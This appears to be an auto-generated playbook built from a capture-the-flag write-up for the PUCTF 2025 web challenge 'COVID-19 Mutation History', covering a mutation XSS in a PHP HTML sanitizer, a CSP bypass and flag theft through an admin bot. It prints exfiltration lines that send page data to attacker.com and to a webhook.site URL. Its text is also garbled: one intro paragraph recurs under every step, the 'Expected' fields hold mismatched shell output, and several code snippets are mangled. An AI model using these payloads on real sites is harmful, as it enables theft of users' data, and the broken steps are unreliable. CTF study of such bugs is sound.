---
id: challenge-covid-19-mutation-history-covid-19-a3164a
name: COVID-19 Mutation History - COVID-19 病毒突變歷史
description: Author: @siunam 2 solves / 500 points Intended difficulty: Medium
category: web
triggers: [covid-19 mutation history - covid-19, sql_injection, puctf 2025, covid-19, mutation, history]
tools: [file, docker, dig]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-abf4a94d9d9c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# COVID-19 Mutation History - COVID-19 病毒突變歷史

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-abf4a94d9d9c.json` (`TECH-410C8463EAA6803F`)
**Source validation:** `imported`

## When to use

- COVID-19 Mutation History - COVID-19 病毒突變歷史
- sql_injection
- PUCTF 2025

## Steps

### 1. Source Code Review

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application has 2 services, which are app.puctf25 and bot. In service app.puctf25, it's a web application written in PHP, and the bot service is written in JavaScript with the Express.js framework. Let's head over to service app.puctf25 first. All Documented artifact: INSERT INTO entries VALUES(1, "Flag Variant (F.{target_ip})", "<REDACTED_FLAG>", 1);

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:15(HKT)] └> file COVID-19_Mutation_History.tar.gz COVID-19_Mutation_History.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 61440 ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:16(HKT)] └> tar -v --extract --file COVID-19_Mutation_History.tar.gz ./ ./docker-compose.yml ./bot/ ./bot/Dockerfile [...] ./app/config/docker-php-ext-mysq

### 2. Source Code Review (command 2)

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application has 2 services, which are app.puctf25 and bot. In service app.puctf25, it's a web application written in PHP, and the bot service is written in JavaScript with the Express.js framework. Let's head over to service app.puctf25 first. All Documented artifact: CREATE TABLE entries ( entryId INT AUTO_INCREMENT PRIMARY KEY, title VARCHAR(255) NOT NULL, entryDetails TEXT, protected BOOLEAN );

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:15(HKT)] └> file COVID-19_Mutation_History.tar.gz COVID-19_Mutation_History.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 61440 ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:16(HKT)] └> tar -v --extract --file COVID-19_Mutation_History.tar.gz ./ ./docker-compose.yml ./bot/ ./bot/Dockerfile [...] ./app/config/docker-php-ext-mysq

### 3. Source Code Review (command 3)

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application has 2 services, which are app.puctf25 and bot. In service app.puctf25, it's a web application written in PHP, and the bot service is written in JavaScript with the Express.js framework. Let's head over to service app.puctf25 first. All

```bash
function isAdmin() {
    if (!isset($_SESSION["username"])) {
        return false;
    }

    if ($_SESSION["username"] !== ADMIN_USERNAME) {
        return false;
    }

    return true;
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:15(HKT)] └> file COVID-19_Mutation_History.tar.gz COVID-19_Mutation_History.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 61440 ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:16(HKT)] └> tar -v --extract --file COVID-19_Mutation_History.tar.gz ./ ./docker-compose.yml ./bot/ ./bot/Dockerfile [...] ./app/config/docker-php-ext-mysq

### 4. mXSS for the Win

In the submission page (app/src/submit.php), if we provide POST parameter submit-mutation-title and submit-mutation-details, it'll insert a new record with those parameters' value into table reviews. Since we're only interested in the mutation entry details, we'll focus on these lines: As we can see, the entry details will be sanitized via function sanitizeHTML from app/src/helper/utils.php. Let's walk through that function! First, it'll create a new DOM object instance using DOMDocument and par

```bash
define("ALLOWED_HTML_TAGS", array_flip(array("p", "strong", "b", "em", "ul", "ol", "li")));
```

**Expected:** require_once "helper/utils.php"; [...] if (isset($_POST["submit-mutation-title"]) && isset($_POST["submit-mutation-details"])) { [...] $entryDetails = sanitizeHTML($_POST["submit-mutation-details"]); [...] $insertedId = $database->insertNewReviewMutationEntry($entryTitle, $entryDetails, $reviewToken); } ... function sanitizeHTML($unsafeHtml) { $dom = new DOMDocument(); $dom->loadHTML($unsafeHtml, LIBXML_HTML_NOIMPLIED | LIBXML_HTML_NODEFDTD); [...] } ... function sanitizeHTML($unsafeHtml) { [...

### 5. mXSS for the Win (command 2)

In the submission page (app/src/submit.php), if we provide POST parameter submit-mutation-title and submit-mutation-details, it'll insert a new record with those parameters' value into table reviews. Since we're only interested in the mutation entry details, we'll focus on these lines: As we can see, the entry details will be sanitized via function sanitizeHTML from app/src/helper/utils.php. Let's walk through that function! First, it'll create a new DOM object instance using DOMDocument and par

```bash
return preg_replace('/^/', '', str_replace( array('', '', '', ''), array('', '', '', ''), $objDOM->saveHTML()));
```

**Expected:** require_once "helper/utils.php"; [...] if (isset($_POST["submit-mutation-title"]) && isset($_POST["submit-mutation-details"])) { [...] $entryDetails = sanitizeHTML($_POST["submit-mutation-details"]); [...] $insertedId = $database->insertNewReviewMutationEntry($entryTitle, $entryDetails, $reviewToken); } ... function sanitizeHTML($unsafeHtml) { $dom = new DOMDocument(); $dom->loadHTML($unsafeHtml, LIBXML_HTML_NOIMPLIED | LIBXML_HTML_NODEFDTD); [...] } ... function sanitizeHTML($unsafeHtml) { [...

### 6. mXSS for the Win (command 3)

In the submission page (app/src/submit.php), if we provide POST parameter submit-mutation-title and submit-mutation-details, it'll insert a new record with those parameters' value into table reviews. Since we're only interested in the mutation entry details, we'll focus on these lines: As we can see, the entry details will be sanitized via function sanitizeHTML from app/src/helper/utils.php. Let's walk through that function! First, it'll create a new DOM object instance using DOMDocument and par Documented artifact: ">

**Expected:** require_once "helper/utils.php"; [...] if (isset($_POST["submit-mutation-title"]) && isset($_POST["submit-mutation-details"])) { [...] $entryDetails = sanitizeHTML($_POST["submit-mutation-details"]); [...] $insertedId = $database->insertNewReviewMutationEntry($entryTitle, $entryDetails, $reviewToken); } ... function sanitizeHTML($unsafeHtml) { $dom = new DOMDocument(); $dom->loadHTML($unsafeHtml, LIBXML_HTML_NOIMPLIED | LIBXML_HTML_NODEFDTD); [...] } ... function sanitizeHTML($unsafeHtml) { [...

### 7. CSP Bypass

Now with this mXSS vulnerability, we should be able to read all the protected mutation entries and exfiltrate their content to our attacker website when the bot visits our review link! Well... Not yet. We still have one thing needs to overcome. app/src/helper/utils.php: app/src/helper/constant.php: Based on the above code, the server will set a response header called Content-Security-Policy across all HTTP responses. CSP (Content Security Policy) is a browser feature that will try to minimize th

```bash
<?php
defined("ADMIN_USERNAME") or die("No direct access");

header(CSP_HEADER);
```

### 8. CSP Bypass (command 2)

Now with this mXSS vulnerability, we should be able to read all the protected mutation entries and exfiltrate their content to our attacker website when the bot visits our review link! Well... Not yet. We still have one thing needs to overcome. app/src/helper/utils.php: app/src/helper/constant.php: Based on the above code, the server will set a response header called Content-Security-Policy across all HTTP responses. CSP (Content Security Policy) is a browser feature that will try to minimize th

```bash
define("CSP_HEADER", "Content-Security-Policy: default-src 'self'; script-src 'unsafe-inline';");
```

### 9. CSP Bypass (command 3)

Now with this mXSS vulnerability, we should be able to read all the protected mutation entries and exfiltrate their content to our attacker website when the bot visits our review link! Well... Not yet. We still have one thing needs to overcome. app/src/helper/utils.php: app/src/helper/constant.php: Based on the above code, the server will set a response header called Content-Security-Policy across all HTTP responses. CSP (Content Security Policy) is a browser feature that will try to minimize th

```bash
document.location = `http://attacker.com/?data=${data}`;
```

### 10. Exploitation

Armed with above information, we can create a new mutation entry with the following mXSS payload in the details: In this payload, it'll send a GET request to /mutation.php?id=1 to get the protected flag entry. Then, it'll redirect the victim to our attacker website (In this case it's webhook.site) Note: In the above payload, the // in the URL means its a relative URL, so that you don't need to provide the URL scheme. Flag: PUCTF25{mUt4T1ON_x55_15_4l5o_4NoTH3r_cOv1d19_MUt4t1oN_v4R14Nt_55b02133dcd Documented artifact: response.text()).then(flagResponseText => location = `//webhook.site/7b2499ee-4e16-4d16-8077-64894613930d/?data=${encodeURIComponent(flagResponseText)}`);'>">

## Placeholders to review

`ADMIN_USERNAME`, `ALLOWED_HTML_TAGS`, `CSP_HEADER`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
